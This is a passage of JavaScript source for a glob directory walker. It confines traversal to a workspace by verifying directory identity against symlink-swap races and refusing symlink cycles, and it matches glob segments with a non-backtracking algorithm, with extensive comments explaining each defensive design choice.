 * `walk` (skips the redundant re-lstat-and-resolve below; the pre-open
 * identity check still runs against the resolved target). False for a
 * plain-directory-flagged entry, where `candidateAbs` has not been
 * re-checked since `dirent` was read and may itself now BE a symlink — that
 * case is routed through the same `validateRawPathWithinCwd` confinement
 * check the originally-flagged-symlink branch already has, rather than
 * trusted on `dirent`'s stale word. Either way, both branches funnel into
 * the SAME `openNoFollow`-based verified-open below — there is exactly one
 * implementation of "open and verify", not two.
 *
 * Parent (`parent`: the directory `walk` is inside, with its dev:ino key and,
 * where it has one, its verified fd; null for the walk's root). A child is
 * resolved against that directory, not against its path:
 *   - Linux (`DIR_FD_REOPEN_SUPPORTED`), plain child, parent held open: looked
 *     up and opened as `/proc/self/fd/<parentfd>/<name>`.
 *   - Every other open (the root, a link entry, other platforms, the forced
 *     fallback): after the open, `confirmEntryStillInside` confirms the
 *     directory is still the one verified.
 * The root is canonicalized and opened here too, so it has a held fd and its
 * children use the first form where the platform allows.
 *
 * `__testSeam(target, phase, names?)`, if given, is the ONLY way to hit any of
 * these phases deterministically in a test; a real concurrent race is flaky
 * by construction (see the test file). On every platform it is awaited at
 * these phases: `'before-stat'` immediately before the lstat of a resolved link
 * target; `'before-open'` immediately before the `openNoFollow` call
 * (the pre-open check-to-open window); `'after-open'` (#7910 review round 3)
 * immediately after `openNoFollow` + the fstat-identity check have PASSED and
 * before entries are read — proving a swap landing AFTER a successful,
 * verified open does not retroactively corrupt what was already opened; and
 * `'after-verify'` immediately before the already-open `Dir` is returned to
 * `walk`. The path-based fallback (#7919) adds three more: `'after-opendir'`,
 * between its `opendir(target)` and the lstat re-check that follows it, and,
 * once per verification round inside {@link verifyEntriesUnderParent},
 * `'before-entry-verify'` and `'after-entry-lstat'` — those two also receive
 * the round's entry names as the third argument.
 *
 * SECURITY/DoS (#7910 review round 2) — `visitedDirs`/`dirKey` add a SECOND,
 * independent check alongside the identity one above: once the open is
 * verified, its `dev:ino` is checked against the set of real directories
 * already on the CURRENT descent path (root down to the caller). A hit
 * means this entry's real target is its OWN ancestor — an actual symlink
 * cycle (`selfloop -> .`), not merely a diamond (the same real directory
 * reached twice via two separate, non-overlapping symlinks, which is NOT
 * refused, since `visitedDirs` is path-scoped by `walk`'s own push/pop, not
 * global to the whole walk). Refusing here, BEFORE `walk` ever touches this
 * `Dir`'s entries, is what closes the DoS `walkGlob`'s existing
 * `detHandoff`/`canDescendSymlink` gate does not: that gate answers "was
 * this entry named by a determinate segment", which a self-loop's REPEATING
 * name satisfies at every depth it is encountered, forever — see `walkGlob`'s
 * `visitedDirs` doc for the measured blowup this replaces.
 *
 * Ancestor re-entry (#7916) — the result carries `ancestor: true` when the
 * opened directory is already on the current descent path (`visitedDirs`),
 * and the refusal is the CALLER's: `walk` refuses it only while a `**` would
 * persist into the child (`hasActiveGlobstar`), because a child whose index
 * set has no `**` advances the pattern at every hop and is bounded by the
 * pattern's length (`sub/selfloop/file.txt`, a `**` crossing). Depth only:
 * fan-out is bounded by the deadline and `maxEntries`. On `ancestor: true`
 * the handles are still open and the caller must close them.
 *
 * `dh` is a real `fs.Dir` on Linux, and on the macOS/win32 fallback the
 * Dir-shaped verifyEntriesUnderParent wrapper: async-iterable, `close()`,
 * yielding `{ name, isDirectory(), isSymbolicLink(), isFile() }` typed from the
 * verified lstat. `walk` uses only that shared surface.
 *
 * @returns {Promise<{dh: import('fs/promises').Dir | VerifiedDirLike, path: string, key: string, fh: import('fs/promises').FileHandle|null, ancestor: boolean}|null>}
 */
const DIR_FD_REOPEN_SUPPORTED = process.platform === 'linux'

/**
 * Confirms, after a by-path open, that the directory is still the one verified:
 *   - child entry: the parent directory the walk is inside is a non-link
 *     directory with the dev:ino it was verified with, and the entry's relative
 *     path resolves inside the workspace component by component
 *     (`validateRawPathWithinCwd`);
 *   - root (`parent` null): the opened descriptor is the directory the path
 *     names now. Where `/proc/self/fd` exists the kernel's name for the
 *     descriptor must equal the path; on every platform the canonical path
 *     must still name itself and a fresh lstat of the path must have the
 *     descriptor's dev:ino.
 * Fails closed on any error.
 */
export async function confirmEntryStillInside(target, relPath, realRoot, cwdRealCache, cwdCacheTtl, parent, dirKey, opened) {
  try {
    if (parent === null) {
      if (DIR_FD_REOPEN_SUPPORTED && (await readlink(`/proc/self/fd/${opened.fh.fd}`)) !== target) return false
      if ((await realpath(target)) !== target) return false
      const fresh = await lstat(target, { bigint: true })
      return isVerifiedDirIdentity(fresh, opened.stat)
    }
    const [st, resolved] = await Promise.all([
      lstat(parent.path, { bigint: true }),
      validateRawPathWithinCwd(relPath, realRoot, cwdRealCache, cwdCacheTtl),
    ])
    // `parent` carries a key, not a stat, so this compares keys rather than
    // reusing isStillVerifiedDir.
    if (st.isSymbolicLink() || !st.isDirectory() || st.ino === 0n || dirKey(st) !== parent.key) return false
    return !!resolved && resolved.valid === true
  } catch {
    return false
  }
}
// #7919 — entries the fallback verifies per round (see verifyEntriesUnderParent),
// which is also the most names one timed double swap can disclose. Measured on
// macOS, `**/*` over 5,050 entries (median of 5): 15ms with no verification,
// 117ms verifying one entry at a time (two serial lstats each), 41ms at 8,
// 33ms at 32, 31ms at 128.
const FALLBACK_VERIFY_BATCH = 32

async function openVerifiedDirForDescend(candidateAbs, relPath, realRoot, cwdRealCache, cwdCacheTtl, isKnownSymlink, visitedDirs, dirKey, __testSeam, __testForcePathFallback = false, parent = null) {
  let target = candidateAbs
  let preStat = null
  // A plain entry is opened relative to the parent's verified descriptor where
  // the platform can (Linux), so the parent's path is never resolved again.
  // `openPath` is what is handed to the kernel; `target` stays the logical path.
  const pinnedToParent = !isKnownSymlink && !!parent?.fh && DIR_FD_REOPEN_SUPPORTED && !__testForcePathFallback
  const openPath = pinnedToParent ? `/proc/self/fd/${parent.fh.fd}/${parent.name}` : candidateAbs
  // Anything not opened relative to a held parent descriptor is confirmed
  // after the open (see `confirmEntryStillInside`).
  const recheckAfterOpen = !pinnedToParent
  if (!isKnownSymlink) {
    try {
      preStat = await lstat(openPath, { bigint: true })
    } catch {
      return null // gone since it was listed — nothing to descend into
    }
    if (preStat.isSymbolicLink()) {
      // Became a symlink since `dirent` was read — resolve+confine it exactly
      // like the originally-flagged-symlink branch in `walk` does, instead of
      // trusting `candidateAbs` as a plain directory.
      let resolved
      try {
        resolved = await validateRawPathWithinCwd(relPath, realRoot, cwdRealCache, cwdCacheTtl)
      } catch {
        resolved = null // FAIL CLOSED — ELOOP, EACCES, etc.
      }
      if (!resolved || !resolved.valid) return null
      target = resolved.realPath
      preStat = null // that lstat was for the OLD path — the resolved target needs its own
    } else if (!preStat.isDirectory()) {
      return null // no longer a directory (e.g. swapped for a plain file) — nothing to open
    }
  }

  if (!preStat) {
    if (__testSeam) await __testSeam(target, 'before-stat')
    try {
      preStat = await lstat(target, { bigint: true })
    } catch {
      return null
    }
    if (preStat.isSymbolicLink() || !preStat.isDirectory()) return null
  }

  if (__testSeam) await __testSeam(target, 'before-open')

  // The ABA fix: open with O_NOFOLLOW|O_DIRECTORY (atomic on every platform
  // `openNoFollow` supports — real kernel enforcement on POSIX, a
  // check-open-recheck emulation on win32) and verify identity against the
  // pre-open `lstat` via `fstat` ON THE OPENED HANDLE, never a fresh `lstat`
  // by path. See the doc above for exactly why this closes the round-2 gap.
  let fh
  try {
    fh = await openNoFollow(pinnedToParent ? openPath : target, fsConstants.O_RDONLY | fsConstants.O_DIRECTORY)
  } catch {
    return null // symlink, gone, or otherwise unopenable at this instant — FAIL CLOSED
  }
  let openedStat
  try {
    openedStat = await fh.stat({ bigint: true })
  } catch {
    await fh.close().catch(() => {})
    return null
  }
  if (!isVerifiedDirIdentity(openedStat, preStat)) {
    // The object actually opened is not the one we checked — withhold
    // rather than trust it. Nothing has been read from it yet.
    await fh.close().catch(() => {})
    return null
  }

  if (recheckAfterOpen && __testSeam) await __testSeam(target, 'before-confirm')
  if (recheckAfterOpen && !(await confirmEntryStillInside(target, relPath, realRoot, cwdRealCache, cwdCacheTtl, parent, dirKey, { fh, stat: openedStat }))) {
    await fh.close().catch(() => {})
    return null
  }

  if (__testSeam) await __testSeam(target, 'after-open')

  const key = dirKey(openedStat)
  // Cycle: this real directory is already an ancestor on the CURRENT descent
  // path (#7910 review round 2, DoS). Not a diamond — a diamond's target is
  // not yet in `visitedDirs` because `walk` only holds a key while it is
  // actively inside that directory (or one of its descendants), never after
  // backtracking out of it. The refusal itself is the
  // CALLER's (`ancestor: true` on the result, handles still open for it to
  // close): a re-entry that only a symlink-crossing `**` asked for is bounded
  // by the pattern and is allowed, while one the persisting `**` asked for is
  // the unbounded shape and is refused — see `walkGlob`'s `crossSet` doc.
  const ancestor = visitedDirs.has(key)

  if (DIR_FD_REOPEN_SUPPORTED && !__testForcePathFallback) {
    // Linux: read entries from the SAME open file description — no further
    // path lookup, no further race, ever. See the doc above for the direct
    // verification that this survives the original path being swapped away.
    let dh
    try {
      dh = await opendir(`/proc/self/fd/${fh.fd}`)
    } catch {
      await fh.close().catch(() => {})
      return null
    }
    if (__testSeam) await __testSeam(target, 'after-verify')
    return { dh, path: target, key, fh, ancestor }
  }

  // Fallback (macOS/win32/other — no fd-bound reopen available): a second,
  // path-based `opendir`, immediately re-verified with round 2's original
  // lstat-compare (see the doc above).
  let dh
  try {
    dh = await opendir(target)
  } catch {
    await fh.close().catch(() => {})
    return null
  }
  if (__testSeam) await __testSeam(target, 'after-opendir')
  let postStat
  try {
    postStat = await lstat(target, { bigint: true })
  } catch {
    await dh.close().catch(() => {})
    await fh.close().catch(() => {})
    return null
  }
  const stillSameObject = isVerifiedDirIdentity(postStat, preStat)
  await fh.close().catch(() => {}) // not used for listing on this path — release it now
  if (!stillSameObject) {
    await dh.close().catch(() => {})
    return null
  }
  if (__testSeam) await __testSeam(target, 'after-verify')
  return { dh: verifyEntriesUnderParent(dh, target, preStat, __testSeam, parent === null), path: target, key, fh: null, ancestor }
}

/**
 * #7919 — per-entry post-verification for the path-based fallback above
 * (macOS / win32: no fd-bound directory read). Owner decision recorded on
 * #7919: option 1, pure JS; a native `fdopendir` helper was rejected because
 * `bundle-server.sh` refuses native binaries in the bundle.
 *
 * `dh` came from `opendir(target)` BY PATH, so it is bound to whatever
 * directory `target` named at that instant. The lstat-compare right after it
 * proves `target` is the verified directory AGAIN, not that it was the
 * verified directory WHEN `opendir` ran: a swap to a symlink before
 * `opendir` and a swap back before that lstat hands `walk` a `Dir` open on
 * the OUTSIDE directory, whose entry NAMES would then appear in results.
 *
 * So entries are read in rounds of up to FALLBACK_VERIFY_BATCH, and none
 * reaches `walk` unless, for its round:
 *   1. every name exists under `parentPath` (`lstat(parentPath/name)`, run
 *      concurrently across the round), and THEN
 *   2. `parentPath` is still the verified directory (same dev/ino, not a
 *      symlink).
 * A name read from an outside directory fails step 1 once the real
 * directory is back in place; keeping the swap in place for step 1 fails
 * step 2. Beating both needs the attacker to swap out and back again for
 * EVERY round, landing each restore in the gap between that round's lstats
 * and its parent check — a multi-race that discloses at most one round of
 * names per success, where the unfixed path needed one double swap for the
 * whole directory. A name that exists in BOTH directories discloses
 * nothing: it is a real entry of the verified one.
 *
 * Step 2 failing means the directory was swapped at some point; the rest of
 * it is abandoned (fail closed). Step 1 answering ENOENT with the parent
 * intact is an ordinary concurrent delete; that entry is dropped. Any other
 * lstat error skips that entry; a root where nothing could be checked
 * throws, which Glob reports as an error result.
 *
 * RESIDUAL (not closed): the per-round timed double swap above, bounded to
 * FALLBACK_VERIFY_BATCH names each. Cost: about one lstat per entry plus one
 * per round, on macOS/win32 only — Linux reads through the verified fd and
 * never reaches this wrapper. See FALLBACK_VERIFY_BATCH for the measurement.
 *
 * Returns a `Dir`-shaped object: async-iterable, with `close()`. `walk`
 * consumes it with `for await` and closes it in its `finally`; breaking out
 * of the loop closes `dh` through the generator's own `return`, and the
 * later explicit `close()` rejection is already swallowed there.
 */
/**
 * @typedef {{ name: string, isDirectory: () => boolean, isSymbolicLink: () => boolean, isFile: () => boolean }} VerifiedEntry
 * @typedef {{ [Symbol.asyncIterator]: () => AsyncGenerator<VerifiedEntry>, close: () => Promise<void> }} VerifiedDirLike
 */
function verifyEntriesUnderParent(dh, parentPath, parentStat, __testSeam, isRoot = false) {
  return {
    async * [Symbol.asyncIterator]() {
      const it = dh[Symbol.asyncIterator]()
      let verified = 0
      let unverifiable = 0
      try {
        let exhausted = false
        while (!exhausted) {
          const batch = []
          while (batch.length < FALLBACK_VERIFY_BATCH) {
            const { value, done } = await it.next()
            if (done) { exhausted = true; break }
            batch.push(value)
          }
          if (batch.length === 0) break
          if (__testSeam) await __testSeam(parentPath, 'before-entry-verify', batch.map((d) => d.name))
          // Step 1, concurrently for the whole batch: does each name exist
          // under the parent PATH right now? Keep the lstat result — it is
          // the verified directory's own view of the entry.
          const outcomes = await Promise.all(batch.map((d) =>
            lstat(join(parentPath, d.name)).then(
              (st) => st,
              (err) => (err && err.code === 'ENOENT' ? 'gone' : 'error'),
            )))
          // An entry that could not be checked (anything but ENOENT) is skipped
          // and the listing continues; see the end of the iteration for the root.
          if (__testSeam) await __testSeam(parentPath, 'after-entry-lstat', batch.map((d) => d.name))
          // Step 2, AFTER step 1: is the parent still the verified directory?
          if (!(await isStillVerifiedDir(parentPath, parentStat))) return
          for (let i = 0; i < batch.length; i++) {
            const st = outcomes[i]
            if (st === 'gone') continue // deleted concurrently, parent intact
            if (st === 'error') { unverifiable++; continue }
            verified++
            // Yield the entry's TYPE from the step-1 lstat, never from the
            // Dirent: `dh` may be bound to a swapped-in outside directory, and
            // a name both directories share would otherwise carry the OUTSIDE
            // entry's isDirectory()/isSymbolicLink() into walk's descend and
            // symlink decisions. `name`, `isDirectory()` and `isSymbolicLink()`
            // are all walk reads.
            yield {
              name: batch[i].name,
              isDirectory: () => st.isDirectory(),
              isSymbolicLink: () => st.isSymbolicLink(),
              isFile: () => st.isFile(),
            }
          }
        }
        // A root none of whose entries could be checked is an error result, not
        // a quiet "no matches".
        if (isRoot && unverifiable > 0 && verified === 0) throw new Error(`cannot verify the entries of ${parentPath}`)
      } finally {
        // Closes `dh` on an early exit; a no-op once it is exhausted.
        try { await it.return?.() } catch { /* already closed */ }
      }
    },
    close: () => dh.close(),
  }
}

/**
 * The one directory identity check used by the Glob walk: `stat` (taken with
 * `bigint: true`, from an lstat or from an fstat of an opened handle) describes
 * a real directory, not a symlink, with a nonzero inode, and has the same
 * device and inode as `verifiedStat`. Every term is checked at every call site,
 * so an edit here reaches all of them. `tests/byok-dir-identity-guard.test.js`
 * fails if another hand-written device/inode comparison appears in this file.
 */
function isVerifiedDirIdentity(stat, verifiedStat) {
  return !stat.isSymbolicLink() &&
    stat.isDirectory() &&
    stat.ino !== 0n &&
    stat.dev === verifiedStat.dev &&
    stat.ino === verifiedStat.ino
}

async function isStillVerifiedDir(path, verifiedStat) {
  let st
  try {
    st = await lstat(path, { bigint: true })
  } catch {
    return false
  }
  return isVerifiedDirIdentity(st, verifiedStat)
}

/**
 * #7355 — parse a single glob PATTERN SEGMENT (no `/`) into a token array for
 * {@link segmentMatches}. Scope is exactly the syntax
 * {@link GLOB_PATTERN_SHELL_METACHARS} lets through to `fs.glob`: `*`, `?`,
 * `[...]`/`[!...]`/`[^...]` bracket expressions (with `-` ranges), and
 * `{a,b}` brace alternation (recursive — an alternative may itself contain
 * any of the above, including nested braces). No backslash escapes: `\` is
 * rejected from every Glob pattern upstream, so none are interpreted here
 * either — every other character is a literal.
 *
 * #7898 (this fix) — this used to compile straight to a `RegExp` (`*`/`?` as
 * `[\s\S]*`/`[\s\S]`, `{a,b}` as `(?:a|b)`), tested via `RegExp#test` in
 * {@link caseCheckPasses}. That is a BACKTRACKING regex: a segment shaped
 * like `*a*a*a*a*a*a*a*a*a*a*a*a*a*a*a*a*a*a*a*a*b` tested against a REAL
 * on-disk name that almost-but-doesn't match (`'a'.repeat(n)`, no trailing
 * `b`) is the textbook catastrophic-backtracking shape — measured: 0.03ms at
 * n=20, 811ms at n=30, 5.9s at n=32, and it only gets worse from there (each
 * +2 chars roughly 7-8x's the previous run). This check runs SYNCHRONOUSLY,
 * once per real directory entry `walkGlob` (#7901) reads, interleaved with
 * `runGlob`'s own 30s walk-timeout race rather than after it — but a single
 * over-budget call would still block the event loop for its own duration
 * regardless of the race around it, so nothing upstream of the complexity cap
 * below may assume this check is cheap. `**`-count no longer fails this class
 * of pattern closed before reaching the regex either (that was this exact
 * defect class's OWN prior fix, in this same commit, removing the `ambiguous`
 * short-circuit for 2+ `**` segments) — so every pattern shape now reaches
 * this segment matcher, which is why it has to be safe on its own rather than
 * relying on an upstream fail-closed path to shield it.
 *
 * The replacement is a token list consumed by an iterative, non-backtracking
 * DP ({@link segmentMatches}) — the same technique {@link caseCheckPasses}
 * already uses one level up for `**` across path segments, just applied one
 * level down, per CHARACTER, to `*`/`?` within a single segment. Verified
 * behaviorally identical to the former regex compiler across 20,000 random
 * (pattern, string) pairs before this fix landed, and safe: n=5000 against
 * the exact pathological pattern above now takes ~5ms, not "does not finish".
 *
 * `*`/`?` match a literal newline within a segment too (a filename may
 * legally contain one — see #7357): the DP advances by testing `str[j]`
 * directly against no character at all (`any`/`star`), never through a `.`-
 * style regex metachar that would need `[\s\S]` to include `\n` — matching
 * every character, newlines included, needs no special-casing here.
 *
 * DOT HANDLING (#7901) — added when `walkGlob` became this matcher's OWN
 * candidate source rather than a post-hoc re-check over candidates `fs.glob`
 * already filtered. `fs.glob`'s default (verified directly against Node 22's
 * `glob()`) never lets a bare `*`, `?`, or an ordinary bracket class stand for
 * a REAL segment's leading dot: `*.ts` does not match `.env`, `?env` does
 * not, `[.a]env`/`[a.]env` (a class with more than one member, even when `.`
 * is one of them) does not, `[^a]env`/`[!a]env` (a negated class that would
 * incidentally accept `.` under ordinary regex semantics) does not — only a
 * LITERAL leading `.` (`.env*`, `.[a-z]*`) reaches a dotfile, with exactly one
 * observed exception: `[.]` — a non-negated class whose SOLE member is a
 * literal dot — is privileged the same as a literal `.` (`[.]env` matches
 * `.env`); a class with any other member alongside the dot is not. This is
 * encoded as `soleDot` on a `class` token ({@link parseBracketExpr}) and
 * enforced by {@link advanceToken}'s dot guard, which triggers ONLY at real
 * offset 0 — everywhere else a `.` is an ordinary character, matched like any
 * other. `**` gets no such exception ever (it carries no literal text of its
 * own to be "explicit" with): see {@link walkGlob}'s own dot check.
 */
function parseSegmentTokens(seg) {
  const tokens = []
  // #7951 review — every `{` this loop reaches asks where its group closes.
  // Answered from ONE bracket-aware pairing pass over the segment, built on
  // first use, instead of one forward rescan per `{` — see braceCloseTable's
  // doc for the measured cubic cost a per-`{` rescan has once pairing skips
  // bracket expressions.
  let closeTable = null
  // #7965 — a `[` after the last `]` cannot open a class (there is no `]`
  // left to close it), so asking {@link parseBracketExpr} about it only buys a
  // full `indexOf` to the end that finds nothing, plus an allocation: per `[`
  // of an unclosed run, i.e. quadratic. One lookup up front, then those `[`
  // are literals without a scan. Same skip as {@link hostBraceNestingDepth}'s.
  const lastClose = seg.lastIndexOf(']')
  let i = 0
  while (i < seg.length) {
    const c = seg[i]
    if (c === '*') {
      tokens.push({ t: 'star' })
      i++
    } else if (c === '?') {
      tokens.push({ t: 'any' })
      i++
    } else if (c === '[') {
      const parsed = i < lastClose ? parseBracketExpr(seg, i) : null
      if (parsed) {
        // A bracket class only ever tests ONE character at a time (see
        // `advanceToken`'s 'class' arm) — a single-char regex test can never
        // backtrack, so reusing RegExp here for the class body is safe,
        // unlike compiling the WHOLE segment (including `*`/`?` runs) to one.
        //
        // #7898 round 3 — `parseBracketExpr` accepts any `-`-range TEXT
        // (`[z-a]`, `[9-0]`, `[b-!a!x]` from combining adjacent special
        // characters) without checking the range is in order; JS's `RegExp`
        // constructor rejects an out-of-order range (`Range out of order in
        // character class`) and THROWS, synchronously, from inside
        // `compileCaseCheck` — which runs unconditionally, for every Glob
        // call whose pattern has a bracket segment, before a single directory
        // entry is even read (`runGlob` calls it up front). Nothing between
        // here and `executeBuiltinTool` catches it, so an ordinary "No
        // matches" (confirmed empirically: `fs.glob` itself tolerates
        // `[z-a]bc.ts` and simply matches nothing, it does not throw) turns
        // into a surfaced `Tool Glob failed: Invalid regular expression...`
        // error instead. Fail closed the same way an unclosed `[` or a
        // malformed segment already does elsewhere in this parser: a bracket
        // expression JS cannot compile becomes a token that matches no
        // character, ever — never a crash.
        let re
        try {
          re = new RegExp(`^${parsed.source}$`)
        } catch {
          tokens.push({ t: 'none' })
          i = parsed.next
          continue
        }
        tokens.push({ t: 'class', re, soleDot: parsed.soleDot })
        i = parsed.next
      } else {
        tokens.push({ t: 'lit', ch: '[' })
        i++
      }
    } else if (c === '{') {
      closeTable ??= braceCloseTable(seg)
      const close = closeTable[i]
      if (close === -1) {
        tokens.push({ t: 'lit', ch: '{' })
        i++
      } else {
        const alts = splitTopLevelCommas(seg.slice(i + 1, close))
        // #7951 — a matched `{...}` with NO top-level comma is NOT
        // alternation to `fs.glob` (verified directly: `{dup}` against a
        // real file named `dup` returns no matches, while a real file
        // literally named `{braces}.txt` IS matched by the pattern
        // `{braces}.txt` — same rule `expandBraces` already documents for
        // the slash-spanning path). Before this fix, EVERY matched brace
        // pair became an `alt` token regardless of comma count, so
        // `{dup}` wrongly matched `dup` and `brackets/{braces}.txt` missed
        // the real file entirely.
        //
        // Fix: only compile to `alt` when there is more than one
        // alternative. Otherwise treat the '{' as an ordinary literal
        // token and let THIS SAME loop keep scanning its interior
        // normally — a wildcard/bracket-class inside still functions
        // (`{a*}` still lets `*` match), and a NESTED brace group that
        // DOES have its own top-level comma still expands when the loop
        // reaches it (only the braces immediately enclosing a comma-less
        // body are literal, not everything inside them) — matching
        // `expandBraces`'s "anything expandable nested inside it still
        // expands" rule exactly. The matching '}' is reached later by
        // this same loop's `else` branch, which already treats a bare
        // '}' as a literal character.
        if (alts.length > 1) {
          tokens.push({ t: 'alt', options: alts.map(parseSegmentTokens) })
          i = close + 1
        } else {
          tokens.push({ t: 'lit', ch: '{' })
          i++
        }
      }
    } else {
      tokens.push({ t: 'lit', ch: c })
      i++
    }
  }
  return tokens
}

/**
 * Advance a SET of reachable string offsets in `str` through one
 * {@link parseSegmentTokens} token, without backtracking:
 *   - `lit`/`any`/`class` consume exactly one character from each reachable
 *     offset (O(|reachable|) work — never more than `str.length` offsets are
 *     ever live at once, so this cannot blow up regardless of how the
 *     pattern is shaped).
 *   - `star` matches zero or more characters: once ANY offset is reachable,
 *     every LATER offset becomes reachable too, computed as a prefix-OR scan
 *     from the minimum reachable offset (the same trick {@link caseCheckPasses}
 *     already uses for `**` one level up, here per character) — O(str.length),
 *     never an inner retry loop.
 *   - `alt` (a `{a,b}` brace) tries each alternative from the WHOLE reachable
 *     set at once via a single nested {@link advanceTokens} call per option,
 *     and unions the results — bounded by (alternatives) × (that
 *     alternative's own cost), which is O(str.length) per option regardless
 *     of |reachable|, for the same reason `star` above is: `advanceToken` is
 *     a function that COMMUTES with set union (`f(A ∪ B) = f(A) ∪ f(B)` for
 *     every token type, `star` included — its output only depends on
 *     `min(reachable)`, and `min(A ∪ B) = min(min(A), min(B))`), so feeding
 *     an option the FULL reachable set in one call is provably identical to
 *     feeding it each singleton `{j}` separately and unioning — just without
 *     redoing the option's own O(str.length) work once per `j`.
 *
 *     #7898 round 3 — this used to loop `for (const j of reachable) { for
 *     (const option ...) { advanceTokens(option, str, new Set([j])) } }`,
 *     recomputing each option from scratch for every individual reachable
 *     offset. That is the same shape of accidental quadratic blowup the
 *     `star` fix above exists to avoid, just one level up: a segment built
 *     from L sequential `{*a,*b}`-shaped groups (an ordinary, unremarkable
 *     glob shape — `{*.ts,*.js}` is a completely normal pattern) pays
 *     O(|reachable|) = O(str.length) extra work at EVERY such group, because
 *     each group's own `*` re-expands reachable back to near-`str.length`
 *     before the next group starts. Measured on the un-batched version: a
 *     20×`{*a,*b}` pattern (140 chars) against a 5000-char non-matching real
 *     segment took 12.96 SECONDS; even bounded to a filesystem-realistic
 *     255-byte name, 100 sequential groups (a 700-char pattern, well within
 *     what an attacker can type — nothing upstream caps `pattern` length)
 *     already exceeded 100ms. `compileCaseCheck`/`caseCheckPasses` run
 *     SYNCHRONOUSLY per Glob match (up to `GLOB_COLLECT_CEILING` = 50,000 of
 *     them), after `runGlob`'s own walk-timeout race has already resolved —
 *     the exact single-threaded-event-loop-freeze shape `ccd677c4b` (this
 *     same PR, one commit up) replaced a backtracking RegExp to eliminate,
 *     reintroduced here through the one branch that still had an
 *     |reachable|-proportional term. Batching removes it: this function is
 *     now O(str.length) worst case for every token type, `alt` included.
 *
 * DOT GUARD (#7901) — see parseSegmentTokens's DOT HANDLING doc. `dotGuarded`
 * is true exactly when `str` (the REAL segment name being tested) starts with
 * a literal dot; the guard only ever changes behavior at offset 0, since
 * offset 0 becoming reachable at any LATER token means an earlier token
 * already legitimately consumed the leading dot, and every following
 * character is ordinary. It does not disturb the commutes-with-union property
 * the `alt` batching above relies on: whether 0 stays in a token's output
 * depends only on whether 0 was in its input, independent of anything else in
 * the set, so `f(A ∪ B) = f(A) ∪ f(B)` still holds token-type by token-type.
 */
function advanceToken(token, str, reachable) {
  const n = str.length
  const dotGuarded = n > 0 && str[0] === '.'
  if (token.t === 'star') {
    const next = new Set()
    let min = Infinity
    for (const j of reachable) {
      // #7910 review (item 4) — `*` is NEVER dot-entitled, not even with
      // zero width: dropping offset 0 outright (rather than keeping it
      // reachable via a zero-width self-loop, as an earlier cut did) is what
      // `parseSegmentTokens`'s own doc already promises ("only a LITERAL
      // leading `.` ... reaches a dotfile"). The zero-width carve-out this
      // replaces let a LATER dot-entitled literal consume the leading dot
      // AFTER the star had "passed through" it doing nothing — which made
      // `*.env` match a real `.env` (verified: Node 22's `glob()` returns no
      // matches for `*.env` against `.env`). Offset 0 becoming reachable via
      // a LATER token (one that legitimately consumed the dot itself) is
      // unaffected — this only ever drops offset 0 from THIS token's own
      // output.
      if (dotGuarded && j === 0) continue
      if (j < min) min = j
    }
    if (min !== Infinity) { for (let j = min; j <= n; j++) next.add(j) }
    return next
  }
  const next = new Set()
  if (token.t === 'alt') {
    for (const option of token.options) {
      for (const end of advanceTokens(option, str, reachable)) next.add(end)
    }
    return next
  }
  // A `lit` token whose own character is '.' is always entitled to consume
  // offset 0; a `class` token is entitled only when parseBracketExpr flagged
  // it `soleDot` (the `[.]` exception — see its doc). Every other token type
  // (`any`, an ordinary `class`) is never entitled, matching `fs.glob`'s own
  // default of never letting a bare wildcard stand for a leading dot.
  const dotEntitled = token.t === 'lit' ? token.ch === '.' : token.t === 'class' && token.soleDot === true
  for (const j of reachable) {
    if (j >= n) continue
    if (j === 0 && dotGuarded && !dotEntitled) continue
    const c = str[j]
    if (token.t === 'lit' && c === token.ch) next.add(j + 1)
    else if (token.t === 'any') next.add(j + 1)
    else if (token.t === 'class' && token.re.test(c)) next.add(j + 1)
    // `t: 'none'` (a bracket expression `parseSegmentTokens` could not
    // compile to a RegExp — see its try/catch) intentionally matches no
    // branch above: it consumes nothing, ever, for any character. Fail
    // closed, on purpose, not an omission.
  }
  return next
}

/** Run a whole {@link parseSegmentTokens} token array through {@link advanceToken}, in order. */
function advanceTokens(tokens, str, startReachable) {
  let reachable = startReachable
  for (const token of tokens) {
    reachable = advanceToken(token, str, reachable)
    if (reachable.size === 0) return reachable
  }
  return reachable
}

/**
 * Does a {@link parseSegmentTokens} token array match `str` exactly, start to
 * end (case-sensitively — `lit` compares characters with `===`)? The safe,
 * non-backtracking replacement for `new RegExp(...).test(str)`.
 */
function segmentMatches(tokens, str) {
  const end = advanceTokens(tokens, str, new Set([0]))
  return end.has(str.length)
}

/**
 * Parse a `[...]` bracket expression starting at `seg[openIdx] === '['`.
 * Returns `null` (caller treats `[` as a literal) when there is no closing
 * `]` — the same "unmatched metachar is literal" rule glob implementations
 * use. A `]` immediately after `[` or `[!`/`[^` is a literal `]`, per POSIX.
 *
 * `soleDot` (#7901) — true exactly when this class is `[.]`: non-negated,
 * one member, that member a literal dot. Node's `fs.glob` gives this one
 * shape of bracket class the same "explicit dot" privilege as a bare literal
 * `.` (verified directly: `[.]env` matches a real `.env`), while every other
 * class — `[.a]`, `[a.]`, any negated class, `.` on a `-` end of a range —
 * does not, even when `.` is technically among the characters it accepts. See
 * parseSegmentTokens's DOT HANDLING doc and advanceToken's dot guard, which
 * is the only place this flag is read.
 */
function parseBracketExpr(seg, openIdx) {
  const next = bracketExprEnd(seg, openIdx)
  if (next === -1) return null
  const negate = seg[openIdx + 1] === '!' || seg[openIdx + 1] === '^'
  const body = seg.slice(openIdx + (negate ? 2 : 1), next - 1)
  // '-' is left alone (ranges mean the same thing in a JS class); '^' and ']'
  // are escaped so an unlucky position (leading '^', an already-consumed
  // leading ']') can't be misread as class syntax.
  const classBody = body.replace(/\^/g, '\\^').replace(/\]/g, '\\]')
  return { source: `[${negate ? '^' : ''}${classBody}]`, next, soleDot: !negate && body === '.' }
}

/**
 * Where the bracket expression opening at `seg[openIdx] === '['` ends: the
 * index just past its closing `]`, or -1 when this `[` is a literal. This is
 * {@link parseBracketExpr}'s delimiting rule and its only implementation —
 * that function calls this one — so a scan that only needs to SKIP a bracket
 * expression (`hostBraceNestingDepth`) can do so without building the class
 * source, and cannot disagree with the parser about where the class ends.
 *
 * #7918 review — the native `indexOf` rather than a JS loop: same answer (the
 * first `]` at or after `j`, or none), but a run of unclosed `[` costs one
 * full scan per `[` either way, and #7918's brace expansion can hand up to
 * GLOB_BRACE_EXPANSION_CAP patterns to `compileCaseCheck` per call, so the
 * constant factor of that quadratic is no longer paid once.
 */
function bracketExprEnd(seg, openIdx) {
  let j = openIdx + 1
  if (seg[j] === '!' || seg[j] === '^') j++
  const start = j
